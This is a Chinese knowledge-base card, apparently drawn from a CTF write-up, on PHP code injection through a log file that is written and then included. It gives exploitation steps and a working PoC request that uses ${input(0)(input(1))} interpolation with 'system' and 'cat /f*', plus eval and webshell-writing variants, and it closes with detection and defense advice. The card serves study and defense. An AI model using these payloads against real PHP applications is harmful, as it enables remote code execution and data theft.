---
id: web-php-rce-self-log-write-require-once-interpolation
title: 检测器把用户代码写入 PHP 日志并 require_once：双引号内 ${input(0)(input(1))} 插值执行，危险词拆到其它参数绕黑名单
type: scenario
domain: web
path: web/php/rce
technique: php-self-log-write-require-once-interpolation-rce
tags:
- php
- rce
- code-injection
- file-write
- require-once
- string-interpolation
- thinkphp
- waf-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1117
  verified_at: '2026-12-13T04:47:31+08:00'
  notes: 已对照原文与15张截图核对；图07显示POST /public/index.php请求体code=${input(0)(input(1))}&0=system&1=cat /f*且500页面回显flag，环境PHP7.4.33；本地PHP7.3.4实测双引号内${input(0)(input(1))}插值确实执行动态函数调用；PHP8.2弃用边界已写入卡内；未在目标环境复跑属未验证点
url: /docs/web/php/rce/web-php-rce-self-log-write-require-once-interpolation/
draft: false
kb_aliases:
- 日志文件 require_once 注入
- 代码检测器自包含
- ${} 插值动态函数调用
- input() 动态取参调用
- 引号分号被过滤的代码注入
---

## 一句话结论

当「代码检测器」把用户提交的代码原样写入带 `<?php` 头的日志文件（如 `/tmp/attack.log`、`/tmp/safe.log`）并对该文件 `require_once` 时，日志文件本身就是代码执行 sink；即使过滤掉了 `" ' % \ ;` 与大量危险函数/关键字，仍可提交不依赖引号与分号的 `${input(0)(input(1))}`：写入日志后形如 `$safe_word="${input(0)(input(1))}";`，PHP 解析双引号字符串时对 `${...}` 求值，`input(0)` 取参数 `0=system`、`input(1)` 取参数 `1=cat /f*`，拼成 `system("cat /f*")` 执行，危险词与命令全部放在被过滤字段之外。

## 原理

- **写入点即 sink**：控制器把用户输入拼进日志行——危险分支写 `$attack_word='<code>';`，安全分支写 `$safe_word="<code>";`——随后 `require_once('/tmp/attack.log'|'/tmp/safe.log')` 包含该文件。用户输入因此进入 PHP 代码并被解析执行，业务本身的「记录/回显」功能成了代码注入通道。
- **安全分支是双引号字符串**：`$safe_word="'.$code.'";` 中 `$code` 位于双引号内。PHP 双引号字符串支持 `${expr}` 复杂插值，花括号内表达式在字符串解析阶段求值；`${input(0)(input(1))}` 会先调用 `input(0)` 得到函数名、再以 `input(1)` 为参数调用它。
- **借助框架 helper 把危险词外置**：ThinkPHP 的全局 `input($key)` 返回请求参数。payload `code=${input(0)(input(1))}&0=system&1=cat /f*` 让被检查的 `code` 字段只含 `${input(0)(input(1))}`——不含 `system`、`exec`、`eval` 等黑名单词，也不含引号/分号；真正的函数名与命令放在 `0`、`1` 参数里，绕过了只检查 `code` 的正则。
- **过滤字符的盲区**：正则删除了 `" ' % \ ;`，但 `${}` 插值不需要引号闭合、不需要分号结尾，`$`、`{`、`}`、`(`、`)` 均不在过滤集合内，因此表达式仍然合法。
- **两个分支都执行**：命中危险黑名单时写 attack.log 并包含，未命中时写 safe.log 并包含——无论检测结果如何，只要首次写入已放入 `<?php` 头，后续用户输入行都会被当作 PHP 执行。

## 触发条件

- 应用存在「把用户输入写入文件（日志/缓存/配置文件）→ `include`/`require` 该文件」的代码路径，且文件首行由程序写入 `<?php` 头。
- 写入模板使用双引号字符串，用户输入可进入 `${...}` 位置（或可通过其它插值/闭合手段进入）。
- 过滤为字符黑名单/关键词黑名单，未禁止 `$`、`{`、`}` 或未按 PHP 语法解析。
- 目标 PHP 版本支持双引号 `${expr}` 表达式插值（PHP 8.2 起该写法弃用，旧版本常见；框架 helper 如 `input()`/`request()` 可用作参数取值）。

## 利用步骤

1. 审计检测/日志逻辑：确认用户输入被拼进写入文件的字符串、文件带 `<?php` 头且随后被 `require_once`/`include`。
2. 确认过滤集合：若引号、分号、反斜杠、百分号被删，且 `$ { } ( )` 可用，则选择 `${...}` 插值形态。
3. 找出可用的参数取值 helper（ThinkPHP 的 `input(n)`、Laravel 的 `request()->input(n)`、原生 `$_GET[n]` 等），把函数名与命令拆到独立参数。
4. 提交 `code=${input(0)(input(1))}&0=system&1=cat /f*`（或等价形态），观察响应/日志回显中的命令输出。
5. 若首次请求被写进 attack.log 分支（黑名单命中），后续输入仍会追加到同一文件并被包含，可继续以上述形态执行；若安全分支写入 safe.log，同样生效。

## PoC

```http
POST /public/index.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 45

code=${input(0)(input(1))}&0=system&1=cat /f*
```

写入 safe.log 后的内容形态：

```php
<?php
$safe_word="${input(0)(input(1))}";
```

包含时插值执行 `input(0)(input(1))` → `system("cat /f*")`，命令输出随响应/报错页回显（原文截图在 500 页面顶部直接出现 flag）。

## 变体与关联

- 变体：`${${eval($_POST[x])}}` 嵌套插值（写入模板位于双引号内且 `$`/`{}` 未过滤时），见 [[web-php-rce-imageuploader-pluginconfig-newpath-interpolation-getshell]]；`${file_put_contents($_REQUEST[6],$_REQUEST[66])}` 写 shell 见 [[web-php-rce-douphp-config-reinstall-file-put-contents]]。
- 变体：参数取值不用框架 helper 时可用 `$_GET`/`$_POST` 或 `${${...}}`；动态函数调用本身与 [[web-php-rce-eval-var-dump-superglobal-variable-function]]（`$_GET[1]($_GET[2])`）同源。
- 变体：写入文件不一定叫日志——缓存、审计、模板缓存、配置回写等「写后包含」路径同理，见 [[web-php-rce-foxcms-sitemap-config-write-include-rce]]、[[web-php-rce-webshell-simulated-taint-write-then-include]]。
- 边界：PHP 8.2+ 弃用 `${}` 插值；过滤 `$`、`{`、`}` 或改用单引号写入日志时此 payload 失效；包含前对日志内容做词法校验也会阻断。

## 检测与防御

- 检测：请求参数含 `${`、`input(`、`$GLOBALS`、`$_GET[` 等插值/取参特征；应用日志目录出现带 `<?php` 头且含用户内容的文件；同一请求先写日志再被 include 的调用序列。
- 防御：不要 include 用户可写的日志/缓存文件；日志写入使用 JSON/转义后的单引号字符串，禁止 `$`、`{`、`}` 等插值元字符；检测器在独立进程/沙箱中运行，禁用文件包含类函数；对「写入的文件名」与「包含的文件名」做白名单并确保不可由请求影响。
